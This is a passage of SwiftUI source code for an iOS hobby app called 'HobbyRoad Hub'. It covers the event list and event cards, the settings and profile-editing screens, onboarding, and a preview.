                .padding(.vertical, 8)
                .background(
                    RoundedRectangle(cornerRadius: 20)
                        .fill(viewModel.selectedFilter == filter ? Color("AccentColor") : Color("ElementColor").opacity(0.1))
                )
        }
        .buttonStyle(PlainButtonStyle())
    }
    
    private var eventsListSection: some View {
        LazyVStack(spacing: 16) {
            if viewModel.filteredEvents.isEmpty {
                Text("No events found")
                    .font(.subheadline)
                    .foregroundColor(Color("TextColor").opacity(0.7))
                    .padding()
                    .frame(maxWidth: .infinity)
                    .background(
                        RoundedRectangle(cornerRadius: 12)
                            .fill(Color("ElementColor").opacity(0.1))
                    )
            } else {
                ForEach(viewModel.filteredEvents) { event in
                    eventCard(event)
                }
            }
        }
    }
    
    private func eventCard(_ event: Event) -> some View {
        VStack(alignment: .leading, spacing: 12) {
            // Event Header
            HStack(spacing: 12) {
                Image(systemName: event.category.iconName)
                    .font(.title2)
                    .foregroundColor(Color(hex: event.category.color))
                    .frame(width: 40, height: 40)
                    .background(
                        Circle()
                            .fill(Color(hex: event.category.color).opacity(0.1))
                    )
                
                VStack(alignment: .leading, spacing: 4) {
                    Text(event.title)
                        .font(.headline)
                        .fontWeight(.semibold)
                        .foregroundColor(Color("TextColor"))
                        .lineLimit(2)
                    
                    Text(event.organizer)
                        .font(.caption)
                        .foregroundColor(Color("TextColor").opacity(0.8))
                }
                
                Spacer()
                
                Button(action: {
                    viewModel.toggleBookmark(for: event.id)
                }) {
                    Image(systemName: event.isBookmarked ? "bookmark.fill" : "bookmark")
                        .foregroundColor(event.isBookmarked ? Color("AccentColor") : Color("TextColor").opacity(0.7))
                }
            }
            
            // Event Details
            VStack(alignment: .leading, spacing: 8) {
                Text(event.description)
                    .font(.body)
                    .foregroundColor(Color("TextColor").opacity(0.9))
                    .lineLimit(3)
                
                HStack(spacing: 16) {
                    Label(viewModel.formatEventDate(event), systemImage: "calendar")
                        .font(.caption)
                        .foregroundColor(Color("TextColor").opacity(0.8))
                    
                    Label(event.location.name, systemImage: "location")
                        .font(.caption)
                        .foregroundColor(Color("TextColor").opacity(0.8))
                        .lineLimit(1)
                }
                
                HStack(spacing: 16) {
                    Label(event.formattedCost, systemImage: "dollarsign.circle")
                        .font(.caption)
                        .foregroundColor(Color("AccentColor"))
                    
                    Label(event.difficulty.rawValue, systemImage: "star")
                        .font(.caption)
                        .foregroundColor(Color("TextColor").opacity(0.8))
                    
                    if let maxParticipants = event.maxParticipants {
                        Label("\(event.currentParticipants)/\(maxParticipants)", systemImage: "person.2")
                            .font(.caption)
                            .foregroundColor(Color("TextColor").opacity(0.8))
                    }
                }
            }
            
            // Action Button
            Button(action: {
                if event.isRegistered {
                    viewModel.unregisterFromEvent(event.id)
                } else {
                    viewModel.registerForEvent(event.id)
                }
            }) {
                Text(event.isRegistered ? "Unregister" : "Register")
                    .font(.subheadline)
                    .fontWeight(.medium)
                    .foregroundColor(.white)
                    .frame(maxWidth: .infinity)
                    .padding()
                    .background(
                        RoundedRectangle(cornerRadius: 10)
                            .fill(event.isRegistered ? Color.red : Color("AccentColor"))
                    )
            }
            .disabled(event.isFull && !event.isRegistered)
        }
        .padding()
        .background(
            RoundedRectangle(cornerRadius: 16)
                .fill(Color("ElementColor").opacity(0.1))
        )
    }
}

struct SettingsView: View {
    @ObservedObject var userService: UserService
    @State private var showingDeleteAlert = false
    @State private var showingUserProfile = false
    
    var body: some View {
        NavigationView {
            Form {
                // User Profile Section
                Section {
                    Button(action: {
                        showingUserProfile = true
                    }) {
                        HStack(spacing: 12) {
                            Image(systemName: "person.circle.fill")
                                .font(.system(size: 50))
                                .foregroundColor(Color("AccentColor"))
                            
                            VStack(alignment: .leading, spacing: 4) {
                                Text(userService.currentUser?.name ?? "User")
                                    .font(.headline)
                                    .fontWeight(.semibold)
                                    .foregroundColor(Color("TextColor"))
                                
                                Text(userService.currentUser?.email ?? "")
                                    .font(.subheadline)
                                    .foregroundColor(Color("TextColor").opacity(0.8))
                                
                                Text("Joined \(userService.currentUser?.joinedDate.formatted(date: .abbreviated, time: .omitted) ?? "")")
                                    .font(.caption)
                                    .foregroundColor(Color("TextColor").opacity(0.7))
                            }
                            
                            Spacer()
                            
                            Image(systemName: "chevron.right")
                                .font(.caption)
                                .foregroundColor(Color("TextColor").opacity(0.5))
                        }
                        .padding(.vertical, 8)
                    }
                    .buttonStyle(PlainButtonStyle())
                }
                
                // Preferences Section
                Section("Preferences") {
                    HStack {
                        Image(systemName: "bell")
                            .foregroundColor(Color("AccentColor"))
                            .frame(width: 24)
                        
                        Text("Notifications")
                            .foregroundColor(Color("TextColor"))
                        
                        Spacer()
                        
                        Toggle("", isOn: Binding(
                            get: { userService.currentUser?.preferences.notificationsEnabled ?? false },
                            set: { _ in userService.toggleNotifications() }
                        ))
                        .toggleStyle(SwitchToggleStyle(tint: Color("AccentColor")))
                    }
                    
                    HStack {
                        Image(systemName: "moon")
                            .foregroundColor(Color("AccentColor"))
                            .frame(width: 24)
                        
                        Text("Dark Mode")
                            .foregroundColor(Color("TextColor"))
                        
                        Spacer()
                        
                        Toggle("", isOn: Binding(
                            get: { userService.currentUser?.preferences.darkModeEnabled ?? false },
                            set: { _ in userService.toggleDarkMode() }
                        ))
                        .toggleStyle(SwitchToggleStyle(tint: Color("AccentColor")))
                    }
                    
                    HStack {
                        Image(systemName: "location")
                            .foregroundColor(Color("AccentColor"))
                            .frame(width: 24)
                        
                        Text("Location Services")
                            .foregroundColor(Color("TextColor"))
                        
                        Spacer()
                        
                        Toggle("", isOn: Binding(
                            get: { userService.currentUser?.preferences.locationServicesEnabled ?? false },
                            set: { _ in userService.toggleLocationServices() }
                        ))
                        .toggleStyle(SwitchToggleStyle(tint: Color("AccentColor")))
                    }
                }
                
                // Learning Preferences
                Section("Learning Preferences") {
                    HStack {
                        Image(systemName: "graduationcap")
                            .foregroundColor(Color("AccentColor"))
                            .frame(width: 24)
                        
                        VStack(alignment: .leading, spacing: 4) {
                            Text("Preferred Difficulty")
                                .foregroundColor(Color("TextColor"))
                            
                            Text(userService.currentUser?.preferences.preferredDifficulty.rawValue ?? "Beginner")
                                .font(.caption)
                                .foregroundColor(Color("TextColor").opacity(0.8))
                        }
                        
                        Spacer()
                        
                        Image(systemName: "chevron.right")
                            .font(.caption)
                            .foregroundColor(Color("TextColor").opacity(0.5))
                    }
                    
                    HStack {
                        Image(systemName: "heart")
                            .foregroundColor(Color("AccentColor"))
                            .frame(width: 24)
                        
                        VStack(alignment: .leading, spacing: 4) {
                            Text("Interests")
                                .foregroundColor(Color("TextColor"))
                            
                            Text("\(userService.currentUser?.preferences.interests.count ?? 0) selected")
                                .font(.caption)
                                .foregroundColor(Color("TextColor").opacity(0.8))
                        }
                        
                        Spacer()
                        
                        Image(systemName: "chevron.right")
                            .font(.caption)
                            .foregroundColor(Color("TextColor").opacity(0.5))
                    }
                }
                
                // Data & Privacy
                Section("Data & Privacy") {
                    HStack {
                        Image(systemName: "square.and.arrow.up")
                            .foregroundColor(Color("AccentColor"))
                            .frame(width: 24)
                        
                        Text("Export Data")
                            .foregroundColor(Color("TextColor"))
                        
                        Spacer()
                        
                        Image(systemName: "chevron.right")
                            .font(.caption)
                            .foregroundColor(Color("TextColor").opacity(0.5))
                    }
                    
                    Button(action: {
                        showingDeleteAlert = true
                    }) {
                        HStack {
                            Image(systemName: "trash")
                                .foregroundColor(.red)
                                .frame(width: 24)
                            
                            Text("Delete Account")
                                .foregroundColor(.red)
                            
                            Spacer()
                        }
                    }
                }
                
                // App Info
                Section("About") {
                    HStack {
                        Image(systemName: "info.circle")
                            .foregroundColor(Color("AccentColor"))
                            .frame(width: 24)
                        
                        Text("Version")
                            .foregroundColor(Color("TextColor"))
                        
                        Spacer()
                        
                        Text("1.0.0")
                            .foregroundColor(Color("TextColor").opacity(0.8))
                    }
                    
                    HStack {
                        Image(systemName: "star")
                            .foregroundColor(Color("AccentColor"))
                            .frame(width: 24)
                        
                        Text("Rate App")
                            .foregroundColor(Color("TextColor"))
                        
                        Spacer()
                        
                        Image(systemName: "chevron.right")
                            .font(.caption)
                            .foregroundColor(Color("TextColor").opacity(0.5))
                    }
                }
            }
            .navigationTitle("Settings")
            .navigationBarTitleDisplayMode(.large)
            .preferredColorScheme(.dark)
            .alert("Delete Account", isPresented: $showingDeleteAlert) {
                Button("Cancel", role: .cancel) { }
                Button("Delete", role: .destructive) {
                    userService.deleteAccount()
                }
            } message: {
                Text("This will permanently delete your account and all data. This action cannot be undone.")
            }
            .sheet(isPresented: $showingUserProfile) {
                UserProfileSheet(userService: userService)
            }
        }
    }
}

struct UserProfileSheet: View {
    @ObservedObject var userService: UserService
    @Environment(\.presentationMode) var presentationMode
    @State private var name: String = ""
    @State private var email: String = ""
    
    var body: some View {
        NavigationView {
            Form {
                Section("Profile Information") {
                    TextField("Name", text: $name)
                        .foregroundColor(Color("TextColor"))
                    
                    TextField("Email", text: $email)
                        .foregroundColor(Color("TextColor"))
                        .keyboardType(.emailAddress)
                        .autocapitalization(.none)
                }
                
                Section("Statistics") {
                    let stats = userService.getUserStats()
                    
                    HStack {
                        Text("Total Hours")
                            .foregroundColor(Color("TextColor"))
                        Spacer()
                        Text(String(format: "%.1f", stats["totalHoursSpent"] as? Double ?? 0))
                            .foregroundColor(Color("TextColor").opacity(0.8))
                    }
                    
                    HStack {
                        Text("Days Since Joined")
                            .foregroundColor(Color("TextColor"))
                        Spacer()
                        Text("\(stats["daysSinceJoined"] as? Int ?? 0)")
                            .foregroundColor(Color("TextColor").opacity(0.8))
                    }
                    
                    HStack {
                        Text("Achievements")
                            .foregroundColor(Color("TextColor"))
                        Spacer()
                        Text("\(stats["totalAchievements"] as? Int ?? 0)")
                            .foregroundColor(Color("TextColor").opacity(0.8))
                    }
                    
                    HStack {
                        Text("Favorite Hobbies")
                            .foregroundColor(Color("TextColor"))
                        Spacer()
                        Text("\(stats["favoriteHobbiesCount"] as? Int ?? 0)")
                            .foregroundColor(Color("TextColor").opacity(0.8))
                    }
                }
            }
            .navigationTitle("Profile")
            .navigationBarTitleDisplayMode(.inline)
            .toolbar {
                ToolbarItem(placement: .navigationBarLeading) {
                    Button("Cancel") {
                        presentationMode.wrappedValue.dismiss()
                    }
                    .foregroundColor(Color("AccentColor"))
                }
                
                ToolbarItem(placement: .navigationBarTrailing) {
                    Button("Save") {
                        if let user = userService.currentUser {
                            var updatedUser = user
                            updatedUser.name = name
                            updatedUser.email = email
                            userService.updateUser(updatedUser)
                        }
                        presentationMode.wrappedValue.dismiss()
                    }
                    .foregroundColor(Color("AccentColor"))
                }
            }
        }
        .preferredColorScheme(.dark)
        .onAppear {
            name = userService.currentUser?.name ?? ""
            email = userService.currentUser?.email ?? ""
        }
    }
}

struct OnboardingView: View {
    @AppStorage("hasCompletedOnboarding") private var hasCompletedOnboarding = false
    
    var body: some View {
        VStack(spacing: 30) {
            Spacer()
            
            Image(systemName: "star.circle.fill")
                .font(.system(size: 80))
                .foregroundColor(Color("AccentColor"))
            
            VStack(spacing: 16) {
                Text("Welcome to HobbyRoad Hub")
                    .font(.largeTitle)
                    .fontWeight(.bold)
                    .foregroundColor(Color("TextColor"))
                    .multilineTextAlignment(.center)
                
                Text("Discover new hobbies, track your progress, and connect with a community of passionate learners.")
                    .font(.body)
                    .foregroundColor(Color("TextColor").opacity(0.8))
                    .multilineTextAlignment(.center)
                    .padding(.horizontal)
            }
            
            Spacer()
            
            Button(action: {
                hasCompletedOnboarding = true
            }) {
                Text("Get Started")
                    .font(.headline)
                    .foregroundColor(.white)
                    .frame(maxWidth: .infinity)
                    .padding()
                    .background(Color("AccentColor"))
                    .cornerRadius(12)
            }
            .padding(.horizontal)
            
            Spacer()
        }
        .background(Color("BackgroundColor"))
    }
}

#Preview {
    ContentView()
        .environmentObject(UserService())
        .environmentObject(HobbyService())
        .environmentObject(EventService())
        .environmentObject(ProgressService())
        .environmentObject(CommunityService())
}
